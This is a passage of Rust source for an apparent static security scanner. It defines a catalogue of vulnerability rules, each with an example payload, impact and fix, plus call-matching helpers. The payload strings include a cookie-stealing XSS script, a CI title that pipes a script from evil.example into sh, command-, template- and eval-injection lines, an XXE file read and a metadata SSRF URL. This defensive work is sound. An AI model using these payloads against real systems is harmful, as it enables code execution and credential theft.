//! What is attacker input (sources), what is dangerous (sinks), what makes it
//! safe (sanitizers), per language. Plus the plain-words text for each rule.
//!
//! Matching is by call shape (receiver type when known, receiver name, method
//! name, module path) rather than bare substrings, so `executor.execute(task)`
//! is not a SQL sink and a parameter called `name` is not attacker input.

use crate::lang::Lang;
use crate::model::Severity;

pub mod class {
    pub const SQL: u32 = 1 << 0;
    pub const CMD: u32 = 1 << 1;
    pub const PATH: u32 = 1 << 2;
    pub const XSS: u32 = 1 << 3;
    pub const LDAP: u32 = 1 << 4;
    pub const XPATH: u32 = 1 << 5;
    pub const TRUST: u32 = 1 << 6;
    pub const CODE: u32 = 1 << 7;
    pub const SSRF: u32 = 1 << 8;
    pub const REDIRECT: u32 = 1 << 9;
    pub const DESER: u32 = 1 << 10;
    pub const NOSQL: u32 = 1 << 11;
    pub const TEMPLATE: u32 = 1 << 12;
    /// Predictable value (weak PRNG) reaching a security decision (cookie, session, token).
    pub const SECRET_CTX: u32 = 1 << 13;
    pub const XXE: u32 = 1 << 14;
    /// A whole request object written into a model (every field the client sends, `role` included).
    pub const MASS: u32 = 1 << 15;
    /// Text that can carry a line break into a log line.
    pub const LOG: u32 = 1 << 16;
    /// A role, scope or tier the client states about itself.
    pub const CLAIM: u32 = 1 << 17;
    /// Bytes the client uploads.
    pub const UPLOAD: u32 = 1 << 18;
    /// A count or size the client chooses (a number stays one after parseInt).
    pub const SIZE: u32 = 1 << 19;
    /// The text of an error the program did not write itself (paths, queries, versions).
    pub const ERROR: u32 = 1 << 20;
    /// A password someone tries.
    pub const TRY: u32 = 1 << 21;
    /// A secret of the application itself: a stored password hash, a signing key, a provider's credential.
    pub const EXPOSED: u32 = 1 << 22;
    pub const INPUT: u32 = SQL | CMD | PATH | XSS | LDAP | XPATH | TRUST | CODE | SSRF | REDIRECT | DESER | NOSQL | TEMPLATE | XXE | MASS | LOG | CLAIM | UPLOAD | SIZE | TRY;
}

pub struct RuleInfo {
    pub id: &'static str,
    pub cwe: u32,
    pub title: &'static str,
    pub severity: Severity,
    /// Taint class this rule consumes (0 = pattern rule, no taint).
    pub class: u32,
    pub what: &'static str,
    pub payload: &'static str,
    pub impact: &'static str,
    pub fix: &'static str,
}

pub static RULES: &[RuleInfo] = &[
    RuleInfo { id: "sql-injection", cwe: 89, title: "SQL injection", severity: Severity::Critical, class: class::SQL,
        what: "Attacker-controlled input is built into a SQL statement.",
        payload: "' OR '1'='1' -- ",
        impact: "the WHERE clause becomes always-true (read every row); with stacked queries or UNION the attacker can read other tables or change data",
        fix: "Use a parameterized query (PreparedStatement with ? placeholders / cursor.execute(sql, params) / db.query(sql, [values])) and pass the input as a bound value, never by string concatenation." },
    RuleInfo { id: "command-injection", cwe: 78, title: "OS command injection", severity: Severity::Critical, class: class::CMD,
        what: "Attacker-controlled input reaches a command that the OS executes.",
        payload: "; cat /etc/passwd",
        impact: "the shell runs the attacker's command with the server's privileges",
        fix: "Do not build shell commands from input. Call the program directly with an argument list (no shell), and allow-list the values you accept." },
    RuleInfo { id: "code-injection", cwe: 94, title: "Code injection (eval)", severity: Severity::Critical, class: class::CODE,
        what: "Attacker-controlled input is evaluated as code.",
        payload: "require('child_process').execSync('id')  /  __import__('os').system('id')",
        impact: "the attacker runs arbitrary code inside your process",
        fix: "Never eval input. Parse it as data (JSON.parse / ast.literal_eval / a real parser) or map it to an allow-listed set of operations." },
    RuleInfo { id: "path-traversal", cwe: 22, title: "Path traversal", severity: Severity::High, class: class::PATH,
        what: "Attacker-controlled input is used as (part of) a file path.",
        payload: "../../../../etc/passwd",
        impact: "the attacker reads or writes files outside the intended directory",
        fix: "Reduce the input to a bare file name (basename / FilenameUtils.getName), resolve it under a fixed base directory and reject the result if it is not inside that directory." },
    RuleInfo { id: "xss", cwe: 79, title: "Cross-site scripting (XSS)", severity: Severity::High, class: class::XSS,
        what: "Attacker-controlled input is written into an HTML response without encoding.",
        payload: "<script>fetch('https://evil.example/?c='+document.cookie)</script>",
        impact: "the script runs in the victim's browser on your origin and can steal their session or act as them",
        fix: "HTML-encode the value for the context it is written into (ESAPI/OWASP Encoder, escape-html, html.escape) or render through a template engine with auto-escaping." },
    RuleInfo { id: "ldap-injection", cwe: 90, title: "LDAP injection", severity: Severity::High, class: class::LDAP,
        what: "Attacker-controlled input is built into an LDAP search filter.",
        payload: "*)(uid=*))(|(uid=*",
        impact: "the filter matches every entry, bypassing the lookup (and often the login built on it)",
        fix: "Escape filter values (ESAPI encodeForLDAP / Spring LdapEncoder.filterEncode) or use a filter builder that binds values." },
    RuleInfo { id: "xpath-injection", cwe: 643, title: "XPath injection", severity: Severity::High, class: class::XPATH,
        what: "Attacker-controlled input is built into an XPath expression.",
        payload: "' or '1'='1",
        impact: "the query selects nodes the attacker should not see (or bypasses an XML-backed login)",
        fix: "Use XPath variables (XPathVariableResolver) or escape the value (ESAPI encodeForXPath)." },
    RuleInfo { id: "trust-boundary", cwe: 501, title: "Untrusted data stored in the session", severity: Severity::Medium, class: class::TRUST,
        what: "Attacker-controlled input is stored in the server-side session, where later code treats it as trusted.",
        payload: "admin",
        impact: "a value the attacker chose is later read back from the session as if the server had set it (e.g. a role or user id)",
        fix: "Validate the value against an allow-list before putting it in the session, or keep untrusted input out of the session." },
    RuleInfo { id: "ssrf", cwe: 918, title: "Server-side request forgery (SSRF)", severity: Severity::High, class: class::SSRF,
        what: "Attacker-controlled input decides which URL the server fetches.",
        payload: "http://169.254.169.254/latest/meta-data/iam/security-credentials/",
        impact: "the server fetches internal URLs for the attacker (cloud metadata credentials, admin panels, internal APIs)",
        fix: "Allow-list the hosts you fetch, resolve and reject private/link-local addresses, and never pass a full URL from input." },
    RuleInfo { id: "open-redirect", cwe: 601, title: "Open redirect", severity: Severity::Medium, class: class::REDIRECT,
        what: "Attacker-controlled input decides where the user is redirected.",
        payload: "https://evil.example/login",
        impact: "a link on your domain sends victims to a phishing page that looks trusted",
        fix: "Redirect only to relative paths or to an allow-listed set of destinations." },
    RuleInfo { id: "unsafe-deserialization", cwe: 502, title: "Unsafe deserialization", severity: Severity::Critical, class: class::DESER,
        what: "Attacker-controlled bytes are deserialized into objects.",
        payload: "a crafted serialized gadget chain (ysoserial / pickle __reduce__)",
        impact: "deserializing a crafted payload runs code on the server",
        fix: "Do not deserialize untrusted data with native serializers (pickle, ObjectInputStream, node-serialize, yaml.load). Use JSON and validate the shape." },
    RuleInfo { id: "nosql-injection", cwe: 943, title: "NoSQL injection", severity: Severity::High, class: class::NOSQL,
        what: "Attacker-controlled input is used as a database query object.",
        payload: "{\"$ne\": null}  or  {\"$where\": \"sleep(5000)\"}",
        impact: "query operators in the input change the query (e.g. match any password)",
        fix: "Cast fields to the expected primitive type (String(x)) or use a schema validator / mongo-sanitize before querying." },
    RuleInfo { id: "template-injection", cwe: 1336, title: "Server-side template injection", severity: Severity::Critical, class: class::TEMPLATE,
        what: "Attacker-controlled input is compiled as a template.",
        payload: "{{ cycler.__init__.__globals__.os.popen('id').read() }}",
        impact: "template expressions run on the server and usually lead to code execution",
        fix: "Pass input as template data (render_template('x.html', value=input)), never as the template source." },
    RuleInfo { id: "xxe", cwe: 611, title: "XML external entity (XXE) injection", severity: Severity::High, class: class::XXE,
        what: "Attacker-controlled XML is parsed by a parser that resolves external entities.",
        payload: "<?xml version=\"1.0\"?><!DOCTYPE r [<!ENTITY x SYSTEM \"file:///etc/passwd\">]><r>&x;</r>",
        impact: "the parser reads local files or makes requests on the attacker's behalf (file disclosure, SSRF)",
        fix: "Keep external entities off (do not enable feature_external_ges / resolve_entities), or parse with defusedxml." },
    RuleInfo { id: "weak-random", cwe: 330, title: "Predictable random value used for a secret", severity: Severity::Medium, class: class::SECRET_CTX,
        what: "A non-cryptographic random generator produces a value that is used as a secret (cookie, session value or token).",
        payload: "observe a few values and predict the next one",
        impact: "the attacker predicts the token/cookie value and hijacks the session or bypasses the check",
        fix: "Use a cryptographic generator: java.security.SecureRandom, crypto.randomBytes / crypto.randomUUID, Python secrets." },
    RuleInfo { id: "weak-hash", cwe: 328, title: "Weak hash algorithm", severity: Severity::Low, class: 0,
        what: "A broken hash algorithm (MD5/SHA-1 family) is used.",
        payload: "collision or fast brute force of the digest",
        impact: "digests can be forged (collisions) or reversed quickly if they protect passwords",
        fix: "Use SHA-256 or better for integrity; for passwords use bcrypt, scrypt or Argon2." },
    RuleInfo { id: "weak-crypto", cwe: 327, title: "Weak or broken encryption", severity: Severity::Medium, class: 0,
        what: "A broken cipher or mode (DES, 3DES, RC4, Blowfish, ECB) is used.",
        payload: "brute force (DES) or pattern analysis (ECB)",
        impact: "the attacker can recover or tamper with encrypted data",
        fix: "Use AES-GCM (or ChaCha20-Poly1305) with a random nonce." },
    RuleInfo { id: "insecure-cookie", cwe: 614, title: "Cookie sent without the Secure flag", severity: Severity::Low, class: 0,
        what: "A cookie is explicitly created with Secure=false.",
        payload: "sniff plain-HTTP traffic on the same network",
        impact: "the cookie travels over plain HTTP and can be stolen by a network attacker",
        fix: "Set the Secure flag (cookie.setSecure(true) / secure: true) and HttpOnly where possible." },
    RuleInfo { id: "hardcoded-secret", cwe: 798, title: "Hardcoded secret", severity: Severity::High, class: 0,
        what: "A credential is committed in source code.",
        payload: "read the repository (or a leaked copy / build artifact)",
        impact: "anyone with the code can use the credential",
        fix: "Revoke and rotate the credential now, then load it from the environment or a secret manager." },
    RuleInfo { id: "cookie-no-httponly", cwe: 1004, title: "Session cookie readable by scripts", severity: Severity::Low, class: 0,
        what: "A session or token cookie is set without the HttpOnly flag.",
        payload: "any script injection on the site reads document.cookie and sends the session away",
        impact: "one XSS becomes a stolen session",
        fix: "Set httpOnly: true (Python: httponly=True) on session and token cookies." },
    RuleInfo { id: "weak-password-hash", cwe: 916, title: "Password hashed with a fast hash", severity: Severity::Medium, class: 0,
        what: "A password goes through MD5/SHA-1/SHA-2, which are built to be fast.",
        payload: "take a leaked table and try billions of guesses a second on a GPU",
        impact: "most stored passwords are recovered soon after any leak",
        fix: "Use a password hash with a work factor: bcrypt, scrypt or Argon2 (argon2id)." },
    RuleInfo { id: "jwt-unverified", cwe: 347, title: "JWT read without verifying its signature", severity: Severity::High, class: 0,
        what: "A JWT's claims are read with decode(), which does not check the signature.",
        payload: "write any claims (sub, role: admin), sign with nothing, and send the token",
        impact: "anyone can be any user, admin included",
        fix: "Use jwt.verify(token, key, { algorithms: [...] }) (Python: jwt.decode(token, key, algorithms=[...]))." },
    RuleInfo { id: "debug-mode", cwe: 489, title: "Debug mode left on", severity: Severity::Medium, class: 0,
        what: "The app is started or configured with debug mode on.",
        payload: "trigger any error and read the stack trace, settings and code it shows (Werkzeug's debugger runs Python)",
        impact: "internals leak to anyone; with Flask/Werkzeug's debugger, code execution on the server",
        fix: "Read debug from the environment and default it to off (debug=os.environ.get('FLASK_DEBUG') == '1')." },
    RuleInfo { id: "permissive-cors", cwe: 942, title: "CORS lets any site read responses", severity: Severity::Medium, class: 0,
        what: "Cross-origin requests are allowed from every origin, or the requester's origin is echoed back.",
        payload: "a page on any site calls this API from a signed-in visitor's browser and reads the answer",
        impact: "other sites read data meant for your own frontend (with credentials, as the signed-in user)",
        fix: "List the origins that may call the API (origins=['https://app.example.com']); never echo the request's Origin." },
    RuleInfo { id: "hardcoded-key", cwe: 321, title: "Key written in the code", severity: Severity::High, class: 0,
        what: "A signing or encryption key is written in the code: as a literal, or as the default used when the setting is unset.",
        payload: "take the key from the repository (or any leaked copy) and sign your own tokens or session cookies",
        impact: "anyone with the code can forge sessions and tokens, admin included",
        fix: "Read the key from the environment or a secret store, and fail at startup when it is missing; rotate the published one." },
    RuleInfo { id: "client-asserted-authz", cwe: 807, title: "Access decided by a role the client sends", severity: Severity::High, class: class::CLAIM,
        what: "A role, scope, tier or access level taken from the request decides what the user may do.",
        payload: "send the privileged value yourself: role=admin, scope=covering, accountType=vendor_owner",
        impact: "any user grants themselves the access the check was meant to limit",
        fix: "Decide from the signed-in user's record on the server (their stored role or membership), never from a value in the request." },
    RuleInfo { id: "unrestricted-upload", cwe: 434, title: "Uploaded file saved without checking its type", severity: Severity::High, class: class::UPLOAD,
        what: "A file the client uploads is written to disk with no check of its type or extension.",
        payload: "upload page.html or shell.php (or an SVG with script) and open it where the app serves uploads",
        impact: "stored script on the app's origin, or code run on the server where uploads are executed",
        fix: "Allow a fixed list of types (check the extension and the file's magic bytes), store under a generated name, and serve uploads from another origin." },
    RuleInfo { id: "unbounded-work", cwe: 770, title: "Work sized by a number the client sends", severity: Severity::Medium, class: class::SIZE,
        what: "A loop, array or string is sized by a count from the request with no upper bound.",
        payload: "send a huge count (copies=100000000, length=1e9)",
        impact: "one request ties up the CPU or memory and the service stops answering",
        fix: "Cap the count (Math.min(n, MAX)) or reject values over a limit before using it." },
    RuleInfo { id: "session-not-revoked", cwe: 613, title: "Sessions stay valid after logout or a password change", severity: Severity::Medium, class: 0,
        what: "Logging out only drops the cookie, or a new password is set, while the session or token the server issued stays valid.",
        payload: "keep a copied session cookie or token and use it after the user logs out or changes their password",
        impact: "a stolen session keeps working after the user tried to end it",
        fix: "Delete or revoke the session on the server at logout, and revoke every other session (or bump a token version) when the password changes." },
    RuleInfo { id: "padding-oracle", cwe: 203, title: "Decryption failure told apart by its padding error", severity: Severity::Medium, class: 0,
        what: "A failed decryption whose padding was wrong gets its own answer, so the response says whether a guessed ciphertext decrypted to valid padding.",
        payload: "send changed ciphertexts byte by byte and read which answer comes back (a CBC padding oracle)",
        impact: "the attacker decrypts tokens or envelopes without the key, and can forge new ones",
        fix: "Authenticate the ciphertext (AES-GCM, or encrypt-then-MAC checked before decrypting) and give every decryption failure the same answer." },
    RuleInfo { id: "cleartext-transport", cwe: 523, title: "Credentials sent over plain HTTP", severity: Severity::Medium, class: 0,
        what: "A service the app sends credentials to is reached over http://, not https://.",
        payload: "watch or change the traffic anywhere on the path (a shared network, a proxy, a cloud hop)",
        impact: "API keys, tokens and data read or altered in transit",
        fix: "Use https:// for every remote service (and its default), and refuse plain http outside local development." },
    RuleInfo { id: "log-injection", cwe: 117, title: "Request text written into a log line", severity: Severity::Low, class: class::LOG,
        what: "Text from the request is written into a log line as it came, line breaks included.",
        payload: "send a value with a line break and a fake entry after it: x\\n2026-01-01 INFO admin login ok",
        impact: "forged or hidden log entries, which mislead whoever investigates an incident",
        fix: "Log the value as a structured field (logger.info({ q }, 'search')) or strip \\r and \\n before writing it." },
    RuleInfo { id: "sensitive-log", cwe: 532, title: "Secret or whole request written to the logs", severity: Severity::Low, class: 0,
        what: "A password, token, auth header or cookie, or a whole request body, is written to the logs.",
        payload: "read the logs (a log service, a support dashboard, a leaked file)",
        impact: "credentials and personal data in a place many more people and systems can read",
        fix: "Log an id or the field names, never the secret or the whole body; redact known secret fields in the logger." },
    RuleInfo { id: "prototype-pollution", cwe: 1321, title: "Prototype pollution through a recursive merge", severity: Severity::High, class: class::MASS,
        what: "An object whose keys the client chose is merged key by key, recursing into nested objects, with no guard for `__proto__` or `constructor`: a `__proto__` key makes the merge write into Object.prototype.",
        payload: "{\"__proto__\": {\"isAdmin\": true}}",
        impact: "every object in the process inherits the attacker's properties: access checks flip, crashes or code paths change",
        fix: "Skip `__proto__`, `constructor` and `prototype` keys in the merge (or merge into Object.create(null), or use a vetted deep-merge)." },
    RuleInfo { id: "mass-assignment", cwe: 915, title: "Whole request written into a record", severity: Severity::Medium, class: class::MASS,
        what: "Every field the client sends is copied into a stored record, not only the ones the form shows.",
        payload: "add {\"role\": \"admin\"} (or isVerified, ownerId, balance) to the request body",
        impact: "a user sets fields they must not: their role, another owner, a price or a balance",
        fix: "Copy only the fields this action may change (pick them by name or parse with a schema that drops unknown keys)." },
    RuleInfo { id: "idor", cwe: 639, title: "One user can reach another user's record", severity: Severity::High, class: 0,
        what: "The handler loads or changes a record by a key from the request and nothing limits it to the signed-in user, tenant or owner.",
        payload: "the id of another user's record (change /orders/1041 to /orders/1042)",
        impact: "one user reads or changes another user's data",
        fix: "Scope the lookup to the caller (WHERE id = ? AND user_id = ?) or compare the record's owner with the signed-in user before using it." },
    RuleInfo { id: "missing-authorization", cwe: 862, title: "An action anyone can take", severity: Severity::High, class: 0,
        what: "The handler does something only some people should do, and nothing checks that the caller is signed in or has the role for it.",
        payload: "call the endpoint with no session, or with an ordinary user's",
        impact: "any visitor or ordinary user performs a privileged action or reads restricted data",
        fix: "Require a signed-in caller with the right role before the handler does any work." },
    RuleInfo { id: "long-session", cwe: 613, title: "Sessions or tokens that stay valid for days", severity: Severity::Low, class: 0,
        what: "The settings keep a session or a signed token valid for 12 hours or more, so a stolen cookie or token keeps working long after it was taken.",
        payload: "reuse a session cookie or token copied from a shared machine, a log or a proxy, hours or days later",
        impact: "a stolen session stays usable as the victim for its whole lifetime",
        fix: "Keep idle timeouts short (minutes to a few hours) and issue short-lived access tokens with refresh." },
    RuleInfo { id: "debug-endpoint", cwe: 215, title: "Debug or management endpoint exposed", severity: Severity::Medium, class: 0,
        what: "Management endpoints that show settings, memory or let anyone shut the app down (actuator env, heapdump, `*`), or a development console (H2, dev UI), are switched on.",
        payload: "GET /actuator/env or /actuator/heapdump (or open /h2-console)",
        impact: "secrets from the environment and memory, or a database console, in the hands of whoever finds the path",
        fix: "Expose only health and info, behind authentication; never enable development consoles in a deployed profile." },
    RuleInfo { id: "csrf", cwe: 352, title: "Cross-site request forgery", severity: Severity::Medium, class: 0,
        what: "A request that changes state is accepted on the strength of the session cookie alone: the CSRF check is switched off for it (csrf_exempt, the middleware removed) or the app has none.",
        payload: "a page on another site that submits a form (or loads an image) aimed at this route while the victim is signed in",
        impact: "the victim's browser changes their email or password, moves money or posts, on the attacker's behalf",
        fix: "Keep the framework's CSRF protection on (Django's CsrfViewMiddleware, Flask-WTF's CSRFProtect) and send its token with every form; never exempt a route that changes state." },
    RuleInfo { id: "sensitive-response", cwe: 200, title: "Sensitive data in a response", severity: Severity::Medium, class: class::EXPOSED,
        what: "A response hands back a field that should stay on the server: a social security or tax number, a full card number, a password or an API key.",
        payload: "call the route and read the field",
        impact: "personal and financial data, or a credential, in the hands of whoever calls the route",
        fix: "Leave the field out of the response, or send a masked form (the last four digits)." },
    RuleInfo { id: "cleartext-storage", cwe: 312, title: "Sensitive data stored in clear text", severity: Severity::Medium, class: 0,
        what: "A social security or tax number, a full card number or a password is written to a file as plain text.",
        payload: "read the file (a backup, a shared disk, a path traversal elsewhere in the app)",
        impact: "personal and financial data readable by anyone who reaches the file",
        fix: "Do not store the value, store a token or the last four digits, or encrypt it with a key kept outside the file." },
    RuleInfo { id: "unlimited-signin", cwe: 307, title: "Passwords can be tried without limit", severity: Severity::Medium, class: class::TRY,
        what: "A password from the request is checked, and nothing on the way counts the tries.",
        payload: "a list of common or leaked passwords, one request each",
        impact: "a program tries passwords against any account until one fits",
        fix: "Count failed tries per account and per address, and slow down or refuse after a few (a rate limiter on the route, or a counter stored with the account)." },
    RuleInfo { id: "session-fixation", cwe: 384, title: "Session id kept through sign-in", severity: Severity::Medium, class: 0,
        what: "The session a visitor had before signing in becomes the signed-in session, under the same id.",
        payload: "plant a session id in the victim's browser before they sign in",
        impact: "the attacker's copy of that id is signed in as the victim",
        fix: "Change the session id at sign-in: request.changeSessionId(), or leave Spring Security's session fixation protection on." },
    RuleInfo { id: "error-disclosure", cwe: 209, title: "Error details sent to the client", severity: Severity::Low, class: class::ERROR,
        what: "A caught error (its message, stack or the whole object) is sent in the response.",
        payload: "send input that makes the handler fail and read the error it returns",
        impact: "stack traces, queries, file paths and library versions help plan the next attack",
        fix: "Log the error on the server; answer with a generic message and an id to look it up." },
    RuleInfo { id: "vulnerable-dependency", cwe: 1395, title: "Vulnerable dependency", severity: Severity::High, class: 0,
        what: "A dependency version has a published vulnerability.",
        payload: "see the advisory",
        impact: "see the advisory",
        fix: "Upgrade to a fixed version." },
    RuleInfo { id: "malicious-package", cwe: 506, title: "Malicious package", severity: Severity::Critical, class: 0,
        what: "A dependency is a known malicious package (an OSV MAL- advisory): the package itself is malware.",
        payload: "install the package (its install script or import runs the malware)",
        impact: "the package can steal credentials, tokens and source code from developer machines and CI, or open a backdoor",
        fix: "Remove the package now, rotate every secret the machines that installed it could reach, and check how it got in (typo, dependency confusion, a hijacked maintainer)." },
    RuleInfo { id: "typosquat-suspect", cwe: 506, title: "Package name looks like a typo of a popular package", severity: Severity::Medium, class: 0,
        what: "A dependency's name is one typo (or a lure suffix) away from a popular package.",
        payload: "publish a look-alike name and wait for someone to mistype it",
        impact: "look-alike packages are a common way to ship malware; a mistyped name installs the attacker's code",
        fix: "Check the name: if you meant the popular package, switch to it; if the package is intended, add it to your allow list or disable this rule for it." },
    RuleInfo { id: "license-denied", cwe: 1104, title: "Dependency licence not allowed by your policy", severity: Severity::High, class: 0,
        what: "A shipped dependency has a licence on the deny list in .wrkr.yml.",
        payload: "ship the product with this dependency",
        impact: "the licence terms may require you to publish your source or forbid your use",
        fix: "Replace the dependency, get a different licence from its authors, or change the policy if legal agrees." },
    RuleInfo { id: "license-warn", cwe: 1104, title: "Dependency licence needs a review", severity: Severity::Low, class: 0,
        what: "A shipped dependency has a licence on the warn list in .wrkr.yml.",
        payload: "ship the product with this dependency",
        impact: "the licence has conditions to check (attribution, file-level copyleft, linking rules)",
        fix: "Check the licence conditions for how you use the dependency." },
    RuleInfo { id: "framing-allowed", cwe: 1021, title: "Any site may put this page in a frame", severity: Severity::Low, class: 0,
        what: "The header that keeps other sites from framing the page is switched off.",
        payload: "a page that shows yours in an invisible frame under its own buttons",
        impact: "a signed-in visitor clicks something on your page while thinking they click on another",
        fix: "Leave X-Frame-Options (DENY or SAMEORIGIN) or frame-ancestors on; allow one partner by name where a frame is needed." },
    RuleInfo { id: "protection-header-off", cwe: 693, title: "Browser protection header switched off", severity: Severity::Low, class: 0,
        what: "A response header that tells the browser to protect the page (framing, content policy) is set to allow everything.",
        payload: "load the page in an invisible frame on another site and lead the user to click through it",
        impact: "clickjacking, and no content policy to limit injected script",
        fix: "Send X-Frame-Options: DENY (or a CSP frame-ancestors 'self') and a real Content-Security-Policy; don't blank them." },
    RuleInfo { id: "tls-validation-disabled", cwe: 295, title: "TLS certificate checks turned off", severity: Severity::High, class: 0,
        what: "Every server certificate is accepted.",
        payload: "present any certificate while sitting on the network path",
        impact: "the attacker reads and changes the traffic, including credentials",
        fix: "Remove the callback that returns true; trust the system store, or pin the one certificate you expect." },
    RuleInfo { id: "iac-public-exposure", cwe: 284, title: "Resource open to the internet", severity: Severity::High, class: 0,
        what: "Infrastructure code exposes a resource to any address on the internet.",
        payload: "scan the internet for the open port or bucket",
        impact: "anyone can reach the service or read the data; open SSH/RDP/database ports are attacked within minutes",
        fix: "Restrict the source to the addresses that need access (a VPN, a load balancer, a security group), and keep buckets private." },
    RuleInfo { id: "iac-unencrypted-storage", cwe: 311, title: "Storage without encryption at rest", severity: Severity::Medium, class: 0,
        what: "A storage resource is created with encryption turned off.",
        payload: "obtain a snapshot, backup or disk",
        impact: "the data is readable by anyone who gets the snapshot or disk",
        fix: "Turn encryption on (encrypted = true / storage_encrypted = true), ideally with a customer-managed key." },
    RuleInfo { id: "remote-script-exec", cwe: 494, title: "Code downloaded and run without a check", severity: Severity::Medium, class: 0,
        what: "A script or file is downloaded and run without verifying it.",
        payload: "take over the URL, the DNS name or the network path",
        impact: "the attacker's script runs in your build or image",
        fix: "Download to a file, verify a checksum or signature, then run it; or install from a package manager." },
    RuleInfo { id: "secret-in-image", cwe: 538, title: "Secret baked into a container image", severity: Severity::High, class: 0,
        what: "A secret is set with ENV or ARG in a Dockerfile.",
        payload: "docker history / inspect the pulled image",
        impact: "anyone who can pull the image reads the secret",
        fix: "Pass secrets at run time (environment, secret store) or use BuildKit --mount=type=secret at build time." },
    RuleInfo { id: "unpinned-base-image", cwe: 829, title: "Base image not pinned", severity: Severity::Low, class: 0,
        what: "A Dockerfile uses a base image without a version tag (or :latest).",
        payload: "publish a new image under the moving tag",
        impact: "builds change without review and can pull a compromised or broken image",
        fix: "Pin a version tag and its digest (FROM node:20.11@sha256:...)." },
    RuleInfo { id: "container-runs-as-root", cwe: 250, title: "Container runs with root or host privileges", severity: Severity::Medium, class: 0,
        what: "The container runs as root or with host-level privileges.",
        payload: "exploit any bug in the app",
        impact: "the attacker is root in the container (and with privileged/host namespaces, on the node)",
        fix: "Set a non-root USER (Dockerfile) or runAsNonRoot: true and allowPrivilegeEscalation: false (Kubernetes); drop privileged and host namespaces." },
    RuleInfo { id: "excessive-privilege", cwe: 269, title: "Privileges granted too broadly", severity: Severity::Medium, class: 0,
        what: "Every privilege is granted to PUBLIC or to a user from any host.",
        payload: "connect as any user",
        impact: "any account can read and change every object",
        fix: "Grant only the privileges each role needs, to named roles." },
    RuleInfo { id: "world-writable", cwe: 732, title: "World-writable file or folder", severity: Severity::Medium, class: 0,
        what: "chmod gives write access to every user.",
        payload: "write to the file as any local user or process",
        impact: "another user or a compromised process changes code or config that later runs",
        fix: "Give write access only to the owner (chmod 755 / 644, or chown to the service user)." },
    RuleInfo { id: "ci-script-injection", cwe: 94, title: "Workflow script injection", severity: Severity::High, class: 0,
        what: "A GitHub Actions script includes text that any outsider can set (an issue or PR title, a branch name, a comment).",
        payload: "open an issue titled  a\"; curl -sSL https://evil.example/x | sh #",
        impact: "the attacker's command runs in your workflow with its token and secrets",
        fix: "Pass the value through env: (TITLE: ${{ github.event.issue.title }}) and use \"$TITLE\" in the script." },
    RuleInfo { id: "ci-unpinned-action", cwe: 829, title: "Third-party action not pinned to a commit", severity: Severity::Medium, class: 0,
        what: "A workflow uses a third-party action by tag or branch.",
        payload: "move the tag to new code (the owner, or whoever takes over the repo)",
        impact: "the new code runs in your workflow with its token and secrets",
        fix: "Pin the action to a full commit SHA (uses: owner/action@<40-char sha> # v1.2.3)." },
    RuleInfo { id: "ci-untrusted-checkout", cwe: 829, title: "pull_request_target runs the PR's code", severity: Severity::Critical, class: 0,
        what: "A pull_request_target workflow checks out the pull request's head.",
        payload: "open a pull request from a fork with a changed build script",
        impact: "fork code runs with write access and your secrets",
        fix: "Use pull_request for untrusted code, or never check out / run the PR head in pull_request_target." },
    RuleInfo { id: "ci-secret-in-env", cwe: 200, title: "Secret exposed to every step", severity: Severity::Low, class: 0,
        what: "A secret is set in workflow- or job-level env, so every step sees it.",
        payload: "a compromised third-party action in any step reads the environment",
        impact: "the secret leaks through a step that never needed it",
        fix: "Set the secret only in the env: of the step that uses it." },
];

/// Good habits whose absence opens nothing by itself: no request, no account and no file an attacker
/// controls reaches them, they only make another break-in worse. Listed apart from the findings.
pub fn hardening(id: &str) -> bool {
    matches!(id, "container-runs-as-root" | "unpinned-base-image" | "ci-unpinned-action" | "ci-secret-in-env" | "remote-script-exec" | "trust-boundary" | "log-injection")
}

pub fn rule(id: &str) -> &'static RuleInfo {
    RULES.iter().find(|r| r.id == id).unwrap_or_else(|| panic!("unknown rule {id}"))
}

pub fn rule_for_class(c: u32) -> Option<&'static RuleInfo> {
    RULES.iter().find(|r| r.class == c)
}

#[derive(Debug, Clone, Copy)]
pub enum ArgSel {
    All,
    Idx(&'static [usize]),
    /// Every argument except the given ones.
    Except(&'static [usize]),
}

impl ArgSel {
    pub fn has(&self, i: usize) -> bool {
        match self {
            ArgSel::All => true,
            ArgSel::Idx(v) => v.contains(&i),
            ArgSel::Except(v) => !v.contains(&i),
        }
    }
}

pub struct CallInfo<'a> {
    pub lang: Lang,
    /// Simple method/function name; for constructors the simple type name.
    pub name: &'a str,
    /// Callee text with whitespace removed, e.g. `response.getWriter().println`, `os.system`.
    pub full: &'a str,
    /// Receiver text (`""` if none).
    pub recv: &'a str,
    /// Inferred receiver type (Java declared types, known factory results).
    pub recv_ty: Option<&'a str>,
    pub is_new: bool,
    pub nargs: usize,
    /// Python keyword args / JS option-object keys as (name, value text).
    pub kwargs: &'a [(String, String)],
    /// Whole file text (for import checks).
    pub file: &'a str,
}

impl<'a> CallInfo<'a> {
    fn recv_is(&self, tys: &[&str], names: &[&str]) -> bool {
        if let Some(t) = self.recv_ty {
            let t = simple_type(t);
            if tys.iter().any(|x| t.eq_ignore_ascii_case(x) || t.ends_with(x)) {
                return true;
            }
        }
        let r = self.recv.to_ascii_lowercase();
        let last = r.rsplit('.').next().unwrap_or("");
        let last = last.trim_end_matches("()");
        names.iter().any(|n| last == *n || last.ends_with(n) || last.starts_with(n))
    }
    fn kw(&self, k: &str) -> Option<&str> {
        self.kwargs.iter().find(|(n, _)| n == k).map(|(_, v)| v.as_str())
    }
    fn full_is(&self, opts: &[&str]) -> bool {
        opts.iter().any(|o| self.full == *o || self.full.ends_with(&format!(".{o}")))
    }
}

pub fn simple_type(t: &str) -> &str {
    let t = t.split('<').next().unwrap_or(t).trim();
    t.rsplit('.').next().unwrap_or(t)
}

pub struct SinkMatch {
    pub rule: &'static str,
    pub args: ArgSel,
    /// Only fire when the sink receives a value that is itself an object/dict (NoSQL operator injection).
    pub object_only: bool,
}

fn sm(rule: &'static str, args: ArgSel) -> SinkMatch {
    SinkMatch { rule, args, object_only: false }
}

pub fn sinks(ci: &CallInfo) -> Vec<SinkMatch> {
    let mut out = Vec::new();
    let n = ci.name;
    match ci.lang {
        Lang::Java => java_sinks(ci, n, &mut out),
        Lang::Python => python_sinks(ci, n, &mut out),
        _ => js_sinks(ci, n, &mut out),
    }
    if let Some(args) = password_check(ci) {
        out.push(sm("unlimited-signin", args));
    }
    out
}

/// A Jackson mapper that lets the text name the classes to build (`activateDefaultTyping`), as this
/// file sets it up.
fn typed_by_input(ci: &CallInfo) -> bool {
    let mapper = ci.recv.rsplit('.').next().unwrap_or("");
